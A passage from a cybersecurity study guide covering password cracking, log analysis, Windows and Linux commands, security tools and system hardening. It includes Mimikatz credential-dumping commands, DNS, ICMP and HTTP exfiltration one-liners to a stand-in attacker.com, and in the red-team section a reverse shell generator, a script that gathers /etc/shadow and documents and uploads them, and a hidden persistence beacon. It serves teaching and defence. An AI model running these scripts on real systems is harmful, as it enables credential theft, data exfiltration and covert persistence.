| **CeWL** | Scrape websites for wordlist | `cewl https://example.com -m 5 -w wordlist.txt` |
| **Hashcat** | GPU-accelerated password cracking | `hashcat -m 1000 hashes.txt wordlist.txt` |
| **John the Ripper** | CPU password cracking | `john --format=md5 hashes.txt` |

#### Crunch Examples

```bash
# Generate all 8-character passwords using lowercase
crunch 8 8 abcdefghijklmnopqrstuvwxyz -o wordlist.txt

# Generate with numbers
crunch 8 8 abcdefghijklmnopqrstuvwxyz0123456789 -o wordlist.txt

# Generate with patterns
crunch 8 8 -t admin@%% -o wordlist.txt
# Creates: admin@00, admin@01, admin@02, etc. (%% = digits)

# Generate 4-8 character passwords
crunch 4 8 abc -o wordlist.txt
```

#### CeWL Examples

```bash
# Scrape website for words (minimum 5 characters)
cewl https://example.com -m 5 -w wordlist.txt

# Save to file and follow links
cewl -d 2 https://example.com -w wordlist.txt
# -d 2 = follow links 2 levels deep

# Custom user agent
cewl --user-agent "Mozilla/5.0" https://example.com -w wordlist.txt
```

#### Hashcat Examples

```bash
# MD5 hashing (mode 0)
hashcat -m 0 hashes.txt wordlist.txt

# SHA-1 (mode 100)
hashcat -m 100 hashes.txt wordlist.txt

# NTLM (mode 1000) - Windows hashes
hashcat -m 1000 hashes.txt wordlist.txt

# bcrypt (mode 3200)
hashcat -m 3200 hashes.txt wordlist.txt

# Dictionary + rules
hashcat -m 0 hashes.txt wordlist.txt -r rules.txt

# Hybrid attack (dictionary + pattern)
hashcat -m 0 hashes.txt wordlist.txt -a 6 '?d?d?d?d'
# Appends 4 digits to each word
```

---

## PART 11: HASH TYPES & FORMATS

### Common Hash Types

| Hash Algorithm | Output Size | Example | Status |
|---|---|---|---|
| **MD5** | 128 bits (32 hex chars) | `5d41402abc4b2a76b9719d911017c592` | ❌ Broken (collisions) |
| **SHA-1** | 160 bits (40 hex chars) | `aaf4c61ddcc5e8a2dabede0f3b482cd9aea9434d` | ⚠️ Deprecated |
| **SHA-256** | 256 bits (64 hex chars) | `2c26b46911185131006cba356cb9c6ca8fe6e42d76856d8cb37de6cce3c6b3f0` | ✅ Secure |
| **SHA-512** | 512 bits (128 hex chars) | Very long hex string | ✅ Secure |
| **NTLM** | 128 bits (32 hex chars) | Windows hash format | ⚠️ Weak but still used |
| **bcrypt** | Variable | `$2a$10$...` | ✅ Strong (salted + slow) |
| **SHA512crypt** | Variable | `$6$...` | ✅ Secure |

### Identifying Hash Types

```bash
# By length
32 chars  → MD5, NTLM
40 chars  → SHA-1
64 chars  → SHA-256
128 chars → SHA-512

# By format
Starts with $1$  → MD5crypt
Starts with $2a$ → bcrypt
Starts with $5$  → SHA256crypt
Starts with $6$  → SHA512crypt

# Hashcat modes
john --format=list | head -20
hashcat -m ? <file>  # ? is mode number
```

---

## PART 12: LOG ANALYSIS TOOLS

### Essential Log Analysis Commands

#### Grep (Text Search)

```bash
# Search log file
grep "ERROR" /var/log/syslog

# Case-insensitive search
grep -i "error" /var/log/syslog

# Invert match (show non-matching)
grep -v "^#" config.txt  # Skip comment lines

# Count matches
grep -c "ERROR" /var/log/syslog

# Show line numbers
grep -n "ERROR" /var/log/syslog

# Show context (lines before/after)
grep -A 3 "ERROR" /var/log/syslog  # 3 lines after
grep -B 3 "ERROR" /var/log/syslog  # 3 lines before
grep -C 3 "ERROR" /var/log/syslog  # 3 lines both sides
```

#### Awk (Column Extraction)

```bash
# Print specific columns
awk '{print $1, $3, $5}' file.txt

# Filter by value
awk '$3 > 100 {print $1, $3}' file.txt

# Count occurrences
awk '{count[$1]++} END {for (ip in count) print ip, count[ip]}' access.log

# Sum values
awk '{sum += $2} END {print sum}' numbers.txt

# Extract IPs with failed logins
grep "Failed password" auth.log | awk '{print $NF}' | sort | uniq -c
```

#### Sed (Stream Editing)

```bash
# Replace text
sed 's/old/new/g' file.txt

# Replace in-place (modify file)
sed -i 's/old/new/g' file.txt

# Delete lines
sed '/pattern/d' file.txt

# Extract lines
sed -n '10,20p' file.txt  # Lines 10-20

# Complex replacements
sed -e 's/foo/bar/g' -e 's/baz/qux/g' file.txt  # Multiple substitutions
```

#### Sort & Uniq

```bash
# Sort lines
sort file.txt

# Reverse sort
sort -r file.txt

# Sort numerically
sort -n file.txt

# Remove consecutive duplicates
uniq file.txt

# Remove duplicates and count
uniq -c file.txt

# Combined
sort file.txt | uniq -c | sort -rn  # Count and sort by frequency
```

### Real-World Log Analysis Example

```bash
#!/bin/bash
# Analyze web server access log for suspicious activity

LOG_FILE="/var/log/apache2/access.log"

echo "=== Top 10 IPs ==="
awk '{print $1}' $LOG_FILE | sort | uniq -c | sort -rn | head -10

echo -e "\n=== Top 10 Requested URLs ==="
awk '{print $7}' $LOG_FILE | sort | uniq -c | sort -rn | head -10

echo -e "\n=== Failed Requests (4xx, 5xx) ==="
grep -E ' (4[0-9]{2}|5[0-9]{2}) ' $LOG_FILE | awk '{print $1, $7, $9}' | head -20

echo -e "\n=== IPs with Multiple 404 Errors ==="
grep ' 404 ' $LOG_FILE | awk '{print $1}' | sort | uniq -c | sort -rn | head -10

echo -e "\n=== Possible SQL Injection Attempts ==="
grep -iE "(union|select|insert|delete|drop|or.1=1)" $LOG_FILE | wc -l
```

---

## PART 13: WINDOWS COMMAND REFERENCE

### System Information

```batch
systeminfo                         :: Full system details
wmic qfe get                      :: Installed hotfixes (patches)
wmic os get name,servicepackmajorversion  :: OS version
wmic computersystem get username  :: Current user
```

### User Enumeration

```batch
whoami /groups                     :: Current user's groups
whoami /priv                       :: User's privileges
net user /domain                   :: Domain users
net localgroup administrators      :: Local admin members
net accounts                       :: Password policy
Get-LocalUser                      :: PowerShell: Local users
```

### Network Discovery

```batch
net view                          :: Network computers
net view /domain                  :: Domain computers
net share                         :: Shared resources
netstat -bnao                     :: Network connections with PID
Get-NetIPConfiguration            :: PowerShell: IP config
```

### Process Management

```batch
tasklist /FI "username eq system" /v   :: SYSTEM processes
taskkill /PID 1234 /F             :: Force kill process
wmic process list brief           :: All processes
wmic process where name="explorer.exe" call terminate  :: Kill specific process
```

### WMI Examples (Powerful Windows Info)

```batch
wmic nicconfig get ipaddress,macaddress      :: Network info
wmic computersystem get username             :: Current user
wmic netlogin get name,lastlogon             :: User logon info
wmic desktop get screensaversecure           :: Screen saver settings
wmic logicaldisk get name,size,freespace    :: Disk info
```

---

## PART 14: WINDOWS AUTHENTICATION & CREDENTIAL DUMPING

### Windows Authentication Concepts

| Concept | Meaning | Details |
|---------|---------|---------|
| **NTLM Hash** | Windows password hash format | `Username:Domain:LMHash:NTHash` |
| **LSASS.exe** | Credentials stored in memory | Process handling authentication |
| **SAM Database** | Local user account hashes | Located at `C:\Windows\System32\Config\SAM` |
| **SYSTEM File** | SysKey for SAM decryption | Required to decrypt SAM hashes |
| **Mimikatz** | Credential extraction tool | Dumps plaintext passwords from memory |

### SAM & SYSTEM Files

```powershell
# Windows hashes stored here
C:\Windows\System32\Config\SAM

# Encryption key here
C:\Windows\System32\Config\SYSTEM

# Backup location (often forgotten, unencrypted)
C:\Windows\repair\SAM

# Registry hives
C:\Windows\System32\Config\SOFTWARE    # Installed software
C:\Windows\System32\Config\SECURITY    # Security policies
```

### Credential Dumping Tools

```bash
# Extract Windows hashes (offline)
samdump2 SYSTEM SAM > hashes.txt

# Dump NTLM hashes
john hashes.txt --format=NT

# Mimikatz (on compromised Windows)
mimikatz.exe
> privilege::debug
> sekurlsa::logonpasswords    # Dump plaintext passwords
> lsadump::sam                # Dump SAM hashes
> vault::list                 # Dump password vault
```

---

## PART 15: LINUX ARTIFACTS & EVIDENCE

### Important Log Files

```bash
/var/log/auth.log              # Authentication attempts
/var/log/syslog                # System events
/var/log/apache2/access.log    # Web server access
/var/log/apache2/error.log     # Web server errors
/var/log/mysql.log             # Database logs
/var/log/messages              # General messages
/var/log/secure                # RedHat/CentOS security log
```

### User Activity Artifacts

```bash
~/.bash_history                # Command history
~/.ssh/                        # SSH keys and configs
~/.gnupg/                      # GPG keys
~/.local/share/                # Application data
~/.cache/                      # Cached data
```

### System Configuration Files

```bash
/etc/passwd                    # User accounts (readable)
/etc/shadow                    # Password hashes (root only)
/etc/sudoers                   # Sudo configuration
/etc/crontab                   # System scheduled tasks
/etc/cron.d/                   # Additional cron jobs
~/.crontab                     # User's scheduled tasks
```

---

## PART 16: SECURITY DISTRIBUTIONS

### Kali Linux

**Definition:** Debian-based penetration testing distribution with 600+ pre-installed security tools.

**History:**
- **BackTrack** → **Kali Linux** (2013)
- Maintained by Offensive Security
- Free and open-source

**Versions:**
- **Kali Light**: Minimal installation (~1.2 GB)
- **Kali Full**: Complete with all tools (~3-4 GB)
- **Kali Custom**: Build your own

**Architectures:** i386, amd64, armel, armhf, arm64

#### Kali Setup

```bash
# Update system
apt update
apt upgrade -y
apt dist-upgrade -y

# Install specific tool
apt install nmap

# Enable SSH
systemctl enable ssh
systemctl start ssh

# Test SSH
ssh-keygen -t rsa -b 4096
cat ~/.ssh/id_rsa.pub >> ~/.ssh/authorized_keys
```

#### Linux on ARM

| Architecture | Details | Devices |
|---|---|---|
| **armel** | ARM EABI (older, soft float) | Old ARM devices |
| **armhf** | ARM Hard Float (hardware FPU) | Raspberry Pi, modern ARM |
| **arm64/aarch64** | 64-bit ARM | Modern phones, servers |

### Other Security Distributions

| Distribution | Focus | Base |
|---|---|---|
| **Parrot OS** | Privacy-focused, lightweight | Debian |
| **BlackArch** | 2000+ tools | Arch Linux |
| **Pentoo** | Highly customizable | Gentoo |
| **SANS SIFT** | Digital forensics | Ubuntu |
| **REMnux** | Malware analysis | Ubuntu |

---

## PART 17: CPU ARCHITECTURES

### CPU Architecture Evolution

| Architecture | Details | Era |
|---|---|---|
| **i386** | Intel 80386 - 32-bit | 1985, legacy |
| **i486** | Added integrated FPU | 1989 |
| **i586** | Pentium processors | 1993 |
| **i686** | Pentium Pro and later | 1995, modern 32-bit |
| **x86_64 (amd64)** | 64-bit extension of x86 | 2003, modern standard |

**Why It Matters:** Determines which binaries/kernels you can run on your system.

```bash
# Check your CPU architecture
uname -m      # i686, x86_64, armv7l, etc.

# Check available packages
dpkg --print-architecture
dpkg --print-foreign-architectures
```

---

## PART 18: COMMON EXPLOITS REFERENCE

### Well-Known CVEs

| CVE | Name | Vulnerability | Impact |
|---|---|---|---|
| **MS17-010** | EternalBlue | SMB vulnerability | RCE on Windows |
| **CVE-2019-0708** | BlueKeep | RDP vulnerability | RCE, wormable |
| **CVE-2014-6271** | Shellshock | Bash code injection | RCE on Linux |
| **CVE-2014-0160** | Heartbleed | OpenSSL buffer over-read | Memory leak |
| **CVE-2016-5195** | Dirty COW | Linux kernel privilege escalation | Privilege escalation |
| **CVE-2021-44228** | Log4Shell | Log4j code execution | RCE in Java apps |
| **CVE-2021-34527** | PrintNightmare | Windows Print Spooler | RCE, Privilege escalation |

---

## PART 19: AUTOMATION BEST PRACTICES

### Security Considerations

```bash
#!/bin/bash
# Secure automation script best practices

# 1. Use set -e to exit on errors
set -e

# 2. Use set -u to error on undefined variables
set -u

# 3. Use set -o pipefail to fail if any command in pipe fails
set -o pipefail

# 4. Don't store credentials in scripts
# BAD: password="secret123"
# GOOD: password=$(cat /root/.credentials/db_pass)

# 5. Restrict file permissions
touch /tmp/secrets.txt
chmod 600 /tmp/secrets.txt  # owner read/write only

# 6. Use temporary files securely
tmpfile=$(mktemp)
trap "rm -f $tmpfile" EXIT  # Clean up even if script errors

# 7. Log all actions
exec 1> >(tee -a script.log)
exec 2>&1

# 8. Validate input
if [ -z "$1" ]; then
  echo "Usage: $0 <argument>"
  exit 1
fi

# 9. Use absolute paths
/usr/bin/grep "pattern" /var/log/syslog  # Not just: grep ...

# 10. Run with minimal privileges
# Schedule in cron with specific user, not root
```

---

## PART 20: TASK SCHEDULING

### Linux Cron

```bash
# Edit cron jobs
crontab -e

# Cron syntax: minute hour day month weekday command
* * * * * /path/to/command

# Examples
0 2 * * * /backup.sh              # Daily at 2:00 AM
*/5 * * * * /monitor.sh           # Every 5 minutes
0 0 * * 0 /weekly.sh              # Weekly, Sunday midnight
0 */6 * * * /check-updates.sh     # Every 6 hours
```

### Windows Task Scheduler

```powershell
# Create scheduled task
$trigger = New-ScheduledTaskTrigger -AtLogon
$action = New-ScheduledTaskAction -Execute "C:\script.ps1"
Register-ScheduledTask -TaskName "MyTask" -Trigger $trigger -Action $action

# Run task
Start-ScheduledTask -TaskName "MyTask"

# List tasks
Get-ScheduledTask

# Remove task
Unregister-ScheduledTask -TaskName "MyTask"
```

---

## PART 21: APIs (APPLICATION PROGRAMMING INTERFACES)

### What Is an API?

**API** is a way for programs to communicate with each other and request data/services.

#### REST API Basics

| Term | Meaning |
|------|---------|
| **REST** | Representational State Transfer (web standard) |
| **JSON** | JavaScript Object Notation (data format) |
| **GET** | Retrieve data (read-only) |
| **POST** | Send data (create new) |
| **PUT** | Update existing data |
| **DELETE** | Remove data |

#### Example API Request

```bash
# GET request - retrieve data
curl https://api.example.com/users/123

# POST request - send data
curl -X POST https://api.example.com/users \
  -H "Content-Type: application/json" \
  -d '{"name":"Alice","email":"alice@example.com"}'

# With authentication token
curl -H "Authorization: Bearer TOKEN" \
  https://api.example.com/secure-data
```

---

## PART 22: GIT (VERSION CONTROL)

### What Is Git?

**Git** is version control software for tracking code changes across teams.

#### Essential Git Commands

| Command | Meaning | Example |
|---------|---------|---------|
| `git clone` | Download repository | `git clone https://github.com/user/repo.git` |
| `git add` | Stage changes for commit | `git add file.txt` |
| `git commit` | Save changes with message | `git commit -m "Fix bug"` |
| `git push` | Upload changes to remote | `git push origin main` |
| `git pull` | Download and merge remote changes | `git pull origin main` |
| `git branch` | Create/list branches | `git branch feature-x` |
| `git checkout` | Switch branches | `git checkout main` |
| `git log` | View commit history | `git log --oneline` |

#### Security Risk: Exposed Secrets in Git

**Problem:** Developers accidentally commit API keys, passwords, and credentials to GitHub.

**Example:**
```python
# BAD - credentials in code
API_KEY = "sk-abc123xyz789"
DB_PASSWORD = "MySecurePassword123"
```

**Detection:**
```bash
# Search for secrets in git history
git log -p | grep -i "password\|api_key\|secret"

# Use tools
truffleHog scan filesystem /path/to/repo
```

**Prevention:**
- Use `.gitignore` to exclude sensitive files
- Use environment variables for secrets
- Never commit credentials
- Rotate exposed secrets immediately

---

## PART 23: WINDOWS SECURITY TOOLS

| Tool | Purpose | Use Case |
|------|---------|----------|
| **Procmon (Process Monitor)** | Monitor process/file/registry activity | Malware analysis, debugging |
| **Process Hacker** | Advanced task manager alternative | Process inspection, tree view |
| **dnSpy** | .NET reverse engineering and debugging | Decompile/analyze .NET apps |
| **dotPeek** | .NET decompiler | Analyze compiled .NET binaries |
| **PEiD** | Identify packer/compiler | Detect executable protection |
| **Autoruns** | View all startup programs | Find persistence mechanisms |
| **Wireshark** | Network packet analysis | Capture and analyze traffic |
| **WinDbg** | Windows debugger | Debug kernel and processes |

---

## PART 24: LINUX MONITORING TOOLS

| Tool | Purpose | Example |
|------|---------|---------|
| **htop** | Interactive process viewer (enhanced top) | `htop` |
| **iotop** | Disk I/O monitoring by process | `iotop` |
| **nethogs** | Network bandwidth by process | `nethogs` |
| **netstat / ss** | Network connections and ports | `ss -tuln` (listening ports) |
| **EtherApe** | Graphical network visualizer | Visual network monitoring |
| **nmon** | Comprehensive performance monitoring | `nmon` |
| **iotop** | I/O top process list | Similar to htop for disk I/O |

---

## PART 25: PACKET ANALYSIS

### Network Packet Capture Tools

| Tool | Type | Usage |
|------|------|-------|
| **Wireshark** | GUI packet analyzer | `wireshark` (interactive capture) |
| **Tshark** | CLI Wireshark | `tshark -i eth0 -f "tcp port 80"` |
| **tcpdump** | Command-line packet capture | `tcpdump -i eth0 -w capture.pcap` |
| **Snort** | Intrusion detection system | Detect malicious traffic |
| **Suricata** | Network security monitoring | Analyze traffic for threats |

#### Tcpdump Examples

```bash
# Capture all traffic on eth0
tcpdump -i eth0

# Capture HTTP traffic
tcpdump -i eth0 -n 'tcp port 80'

# Capture and save to file
tcpdump -i eth0 -w capture.pcap

# Read from file
tcpdump -r capture.pcap

# Filter by source IP
tcpdump -i eth0 src 192.168.1.100

# Filter by destination port
tcpdump -i eth0 'tcp port 443'

# Show hex and ASCII
tcpdump -i eth0 -A -X
```

---

## PART 26: COVERT CHANNELS & DATA EXFILTRATION

### DNS Exfiltration

```bash
# Hide data in DNS queries
for file in *.txt; do 
    base64 $file | xxd -p -c 16 | while read line; do 
        dig $line.attacker.com
    done
done

# Attacker receives data in DNS queries
# Can be detected by unusual DNS traffic
```

**How It Works:**
- Encode data in base64
- Convert to hex
- Send as DNS subdomain queries
- Attacker's DNS server receives data
- Works even with restrictive firewalls (DNS usually allowed)

### ICMP Exfiltration

```bash
# Hide data in ICMP ping packets
hping3 attacker.com --icmp --sign secretkey --file /etc/passwd

# Attacker captures ICMP packets
# Extract file data from packet payload
```

### HTTP POST Exfiltration

```bash
# Send data via HTTPS POST
curl -X POST -d @sensitive.data https://attacker.com/upload

# More stealthy: embed in normal HTTP traffic
curl -H "User-Agent: Mozilla/5.0" \
     -d "data=$(cat sensitive.file | base64)" \
     https://attacker.com/api/tracking
```

---

## PART 27: RED TEAM SCRIPTING

### Reverse Shell Automation

```bash
#!/bin/bash
# Automated reverse shell generator

ATTACKER_IP=$1
ATTACKER_PORT=$2

echo "#!/bin/bash" > shell.sh
echo "bash -i >& /dev/tcp/$ATTACKER_IP/$ATTACKER_PORT 0>&1" >> shell.sh

chmod +x shell.sh
echo "[+] Reverse shell created: shell.sh"

# On attacker machine: listen for connection
# nc -lvnp $ATTACKER_PORT
```

### Data Exfiltration Script

```bash
#!/bin/bash
# Automated data collection and exfiltration

EXFIL_URL="https://attacker.com/upload"

# Collect sensitive data
echo "Collecting data..."
mkdir /tmp/exfil

# Gather documents
find /home -name "*.pdf" -o -name "*.docx" -o -name "*.xlsx" | head -50 > /tmp/exfil/docs.txt

# Gather credentials
cat /etc/passwd > /tmp/exfil/passwd.txt
sudo cat /etc/shadow > /tmp/exfil/shadow.txt 2>/dev/null

# Gather config files
find /etc -name "*.conf" -o -name "*.config" | xargs tar -czf /tmp/exfil/configs.tar.gz

# Exfiltrate
echo "Exfiltrating data..."
tar -czf /tmp/data.tar.gz /tmp/exfil/
curl -X POST --data-binary @/tmp/data.tar.gz $EXFIL_URL

# Clean up
rm -rf /tmp/exfil /tmp/data.tar.gz
```

### Persistence Script

```bash
#!/bin/bash
# Create persistence mechanisms

# Add to crontab
CRON_JOB="0 * * * * /tmp/beacon.sh"
(crontab -l 2>/dev/null; echo "$CRON_JOB") | crontab -

# Create hidden script
mkdir -p ~/.local/share/hidden
cat > ~/.local/share/hidden/beacon.sh << 'EOF'
#!/bin/bash
# Call home every hour
curl https://attacker.com/ping?id=$(whoami)@$(hostname)
EOF
chmod +x ~/.local/share/hidden/beacon.sh

# Add to bashrc for persistence
echo "~/.local/share/hidden/beacon.sh &" >> ~/.bashrc

echo "[+] Persistence established"
```

---

## PART 28: BLUE TEAM SCRIPTING

### Log Monitoring Script

```bash
#!/bin/bash
# Monitor for suspicious activity

LOG_FILE="/var/log/auth.log"
ALERT_EMAIL="security@example.com"

# Check for failed logins
FAILED_LOGINS=$(grep "Failed password" $LOG_FILE | wc -l)

if [ $FAILED_LOGINS -gt 100 ]; then
  echo "ALERT: $FAILED_LOGINS failed logins detected" | mail -s "Security Alert" $ALERT_EMAIL
fi

# Check for privilege escalation attempts
SUDO_ATTEMPTS=$(grep "sudo" $LOG_FILE | grep "COMMAND" | wc -l)

if [ $SUDO_ATTEMPTS -gt 50 ]; then
  echo "ALERT: Unusual sudo activity detected" | mail -s "Security Alert" $ALERT_EMAIL
fi

# Check for new user accounts
grep "new user" $LOG_FILE | mail -s "Account Creation Alert" $ALERT_EMAIL
```

### Intrusion Detection Script

```bash
#!/bin/bash
# Detect unusual patterns

# Check for unusual processes
ps aux | grep -E "(nc|ncat|netcat|bash|perl|python)" | grep -v grep | while read line; do
  if echo $line | grep -qvE "(systemd|root|sshd)"; then
    echo "SUSPICIOUS PROCESS: $line" >> /var/log/suspicious.log
  fi
done

# Check for unusual network connections
netstat -ano | grep ESTABLISHED | awk '{print $5}' | cut -d: -f1 | sort -u | while read ip; do
  # Check if IP is in known whitelist
  if ! grep -q $ip /etc/whitelist.txt; then
    echo "UNUSUAL CONNECTION FROM: $ip" >> /var/log/suspicious.log
  fi
done
```

---

## PART 29: DATA ENCODING

### Common Encoding Methods

| Method | Purpose | Example |
|--------|---------|---------|
| **Base64** | Encode binary data | `echo "hello" \| base64` |
| **URL Encoding** | Web-safe encoding | `%20` = space, `%2F` = / |
| **Hex** | Base-16 representation | `48656c6c6f` = "hello" |
| **ROT13** | Simple letter rotation | Each letter shifted 13 positions |

#### Encoding Examples

```bash
# Base64
echo "secret" | base64
# Output: c2VjcmV0Cg==

# Decode base64
echo "c2VjcmV0Cg==" | base64 -d

# Hex encoding
echo -n "hello" | xxd -p
# Output: 68656c6c6f

# URL encoding
urlencode() { 
  echo -n "$1" | od -An -tx1 | tr ' ' % | tr -d '\n'
}
urlencode "hello world"
# Output: %68%65%6c%6c%6f%20%77%6f%72%6c%64
```

---

## PART 30: VIRTUALIZATION & LAB AUTOMATION

### Lab Setup Tools

| Tool | Purpose | Use Case |
|------|---------|----------|
| **VirtualBox** | Free virtual machine hypervisor | Home labs, testing |
| **VMware** | Professional hypervisor | Enterprise labs |
| **Vagrant** | Automated VM provisioning | Quick lab setup |
| **Docker** | Container technology | Lightweight isolated environments |
| **KVM** | Linux hypervisor | Linux-native virtualization |

#### Vagrant Example

```ruby
# Vagrantfile - defines VM configuration

Vagrant.configure("2") do |config|
  config.vm.box = "ubuntu/focal64"
  config.vm.network "private_network", ip: "192.168.33.10"
  
  config.vm.provision "shell", inline: <<-SHELL
    apt-get update
    apt-get install -y apache2
  SHELL
end
```

**Usage:**
```bash
vagrant up          # Start VM
vagrant ssh         # Connect to VM
vagrant halt        # Stop VM
vagrant destroy     # Delete VM
```

---

## PART 31: FILE INTEGRITY MONITORING

### File Hash Tools

| Tool | Command | Purpose |
|------|---------|---------|
| **sha256sum** | `sha256sum file.txt` | SHA-256 hash |
| **md5sum** | `md5sum file.txt` | MD5 hash (legacy) |
| **sha1sum** | `sha1sum file.txt` | SHA-1 hash |

#### File Integrity Checking

```bash
# Create hash file
sha256sum /etc/passwd /etc/shadow > /secure/file_hashes.txt

# Verify later
sha256sum -c /secure/file_hashes.txt

# Output:
# /etc/passwd: OK
# /etc/shadow: OK
```

#### AIDE (Advanced Intrusion Detection Environment)

```bash
# Initialize AIDE database
aide --init

# Create new database
mv /var/lib/aide/aide.db.new /var/lib/aide/aide.db

# Check for changes
aide --check

# Output shows added, removed, changed files
```

---

## PART 32: SYSTEM HARDENING TOOLS

| Tool | Purpose | Usage |
|------|---------|-------|
| **lynis** | Security auditing and hardening | `lynis audit system` |
| **rkhunter** | Rootkit detection | `rkhunter --check` |
| **chkrootkit** | Another rootkit scanner | `chkrootkit` |
| **fail2ban** | Block IPs after failed logins | Automatic blocking |
| **AIDE** | File integrity monitoring | Detect unauthorized changes |
| **checksecurity** | Debian security checker | `checksecurity` |

#### Lynis Example

```bash
# Run comprehensive security audit
lynis audit system

# Shows recommendations for:
# - File permissions
# - Network security
# - Application hardening
# - Kernel security parameters
# - Password policy
```

---

## PART 33: DEBIAN PACKAGES & REPOSITORIES

### Debian Package Structure

**.deb files** are actually `ar` archives containing:
- `debian-binary` (version)
- `control.tar.*` (metadata)
- `data.tar.*` (actual files)

**dpkg** vs **apt**:
- **dpkg**: Low-level package tool (file-based)
- **apt**: High-level tool (handles dependencies, repositories)

### Repository System

```
/etc/apt/sources.list structure:
deb http://archive.ubuntu.com/ubuntu focal main restricted universe multiverse
│   │                                  │     │
│   └─ Repository URL                  │     └─ Components
│                                      └─ Distribution codename
└─ Package type (deb = binary, deb-src = source)
```

**Components:**
- **main**: Officially supported packages
- **restricted**: Proprietary drivers
- **universe**: Community maintained
- **multiverse**: Legal/licensing restrictions

### udeb (Micro-deb)

**udeb** files are minimal .deb files for installers:
- Smaller than regular .deb
- Fewer dependencies
- Used during Debian installation

---

## PART 34: NETWORK INTERFACES

### Interface Naming Schemes

| Name | Type | Notes |
|------|------|-------|
| **eth0, eth1** | Ethernet | Old naming convention |
| **enpXsY** | Ethernet | New predictable naming (PCI slot X, port Y) |
| **wlan0** | Wireless | Wi-Fi interface |
| **wifiX** | Wireless | Alternative wireless naming |
| **docker0** | Bridge | Docker virtual interface |
| **veth...** | Virtual | Docker virtual ethernet |
| **lo** | Loopback | 127.0.0.1 (always present) |

---

## PART 35: PAM (PLUGGABLE AUTHENTICATION MODULES)

**PAM** is a modular authentication system allowing flexible authentication configuration.

```bash
# PAM configuration files
/etc/pam.d/sshd     # SSH authentication rules
/etc/pam.d/sudo     # Sudo authentication rules
/etc/pam.d/login    # Login authentication
```

### Example PAM Stack

```
auth required pam_unix.so              # Check Unix password
auth required pam_google_authenticator.so  # Then check 2FA
auth required pam_deny.so              # Deny if above fail
```

**How It Works:**
- First rule: Check password
- Second rule: If password OK, check TOTP
- Third rule: If TOTP fails, deny
- Stack authentication methods without changing programs

---

## PART 36: LINUX SECURITY MODULES

### AppArmor

**AppArmor** is path-based Mandatory Access Control (MAC):
- Ubuntu default
- Profiles stored in `/etc/apparmor.d/`
- Controls what programs can do

```bash
# Enforce AppArmor profile
apparmor_parser -r /etc/apparmor.d/usr.bin.firefox

# Check status
aa-status
```

### SELinux

**SELinux** is label-based Mandatory Access Control:
- RedHat/CentOS default
- Everything has context: `user:role:type:level`
- More granular than AppArmor

```bash
# Check SELinux status
getenforce

# Set to enforcing/permissive/disabled
setenforce Enforcing
```

### TCP Wrappers

**TCP Wrappers** provide simple access control:
```bash
/etc/hosts.allow     # Allowed connections
/etc/hosts.deny      # Denied connections
```

Example:
```
# /etc/hosts.allow
sshd: 192.168.1.0/255.255.255.0  # Allow SSH from subnet

# /etc/hosts.deny
sshd: ALL                          # Deny all others
```

---

## PART 37: WINDOWS REGISTRY & HIVES

### What Are Registry Hives?

**Registry Hives** are files containing parts of Windows Registry:

| Hive | File | Purpose |
|------|------|---------|
| **HKEY_LOCAL_MACHINE (HKLM)** | `SYSTEM`, `SOFTWARE`, `SAM`, `SECURITY` | System-wide settings |
| **HKEY_CURRENT_USER (HKCU)** | `NTUSER.DAT` | Current user settings |
| **HKEY_CLASSES_ROOT (HKCR)** | `SOFTWARE\Classes` | File associations |
| **HKEY_USERS** | `All user NTUSER.DAT files` | All users' settings |
| **HKEY_CURRENT_CONFIG** | Hardware profile info | Device configuration |

### Critical Registry Paths

```
C:\Windows\System32\Config\SAM         # Password hashes (locked when Windows running)
C:\Windows\System32\Config\SYSTEM      # Contains SysKey (decrypts SAM)
C:\Windows\System32\Config\SOFTWARE    # Installed software registry
C:\Windows\System32\Config\SECURITY    # Security policies
C:\Windows\repair\SAM                  # Backup SAM (often unencrypted!)
C:\Windows\System32\winevt\Logs\*.evtx # Event logs
```

---

## PART 38: WINDOWS FILE SYSTEMS

| File System | Details | Advantages | Disadvantages |
|---|---|---|---|
| **FAT16** | Legacy, max 2GB partition | Simple, ancient hardware | Limited features |
| **FAT32** | Legacy, max 4GB file | Portable, USB drives | No permissions, 4GB limit |
| **NTFS** | Modern, full features | Permissions, encryption, compression | Complex |
| **ReFS** | Resilient File System | Better recovery, large files | Newer, less compatible |
| **ExFAT** | External drives | No 4GB limit, portable | No permissions |

---

## PART 39: LINUX SPECIAL FILE TYPES

```bash
ls -l /dev/

# File type indicators:
- = Regular file
d = Directory
c = Character device (stream I/O: keyboard, serial)
b = Block device (block I/O: hard drives, USB)
l = Symbolic link (shortcut)
p = Named pipe (FIFO)
s = Socket (network/IPC endpoint)
```

---

## PART 40: MULTI-PROCESSING & CONCURRENCY

### Understanding Process Management

```bash
# Single-core CPU
Time: [Process A] [Process B] [Process A] [Process B]
     Each process gets time slice (few milliseconds)
     Appears simultaneous but sequential

# Multi-core CPU
Core 1: [Process A              ]
Core 2: [Process B              ]
        Both running truly in parallel

# Hyper-threading (SMT - Simultaneous MultiThreading)
Single core acts like 2 logical CPUs
One physical core → Two logical processors
Shared cache, ALU (arithmetic logic unit)
```

### Why Context Switching?

```bash
Without multitasking: Program 1 must complete before Program 2 starts
With multitasking: Kernel divides CPU time
- Process A gets 10ms
- Save state of Process A
- Context switch
- Process B gets 10ms
- Save state of Process B
- Context switch back to A
Result: Both appear to run simultaneously
```

**Context Switch Cost:**
- Flushing CPU cache
- Saving registers
- Loading new process state
- Too many switches = overhead

---

## PART 41: BOOT PROCESS & ROOTKITS

### Linux Boot Sequence

```
1. BIOS/UEFI POST (Power-On Self-Test)
   └─ Hardware initialization
   
2. MBR/GPT Bootloader
   └─ Located in first sector of disk
   └─ Loads kernel
   
3. Kernel Loading
   └─ vmlinuz (compressed kernel)
   └─ Initializes hardware
   
4. Init System
   └─ systemd (modern)
   └─ SysV init (legacy)
   └─ Starts services
   
5. User Space
   └─ Running services/daemons
   └─ User login prompts
```

### Rootkit Levels

| Level | Location | Detection | Prevention |
|---|---|---|---|
| **Application Level** | User-mode hooks | Process monitoring | Antivirus |
| **Kernel Level** | Loadable kernel modules (LKMs) | Kernel module checking | Signed modules |
| **Boot Level** | MBR/VBR modification | BIOS/firmware check | Secure Boot |
| **Firmware Level** | UEFI/BIOS code | Firmware verification | BIOS locking |
| **Hypervisor Level** | Virtual machine monitor | VM detection | Hypervisor locking |

---

## PART 42: PROCESS & MEMORY MANAGEMENT

### Stack vs Heap

```
Stack:
- Last-In-First-Out (LIFO)
- Function calls and local variables
- Automatically freed when function returns
- Fixed size per thread
- Fast access

Heap:
- Dynamic allocation (malloc/new)
- Survives function returns
- Manual freeing (or garbage collection)
- Large but slower than stack
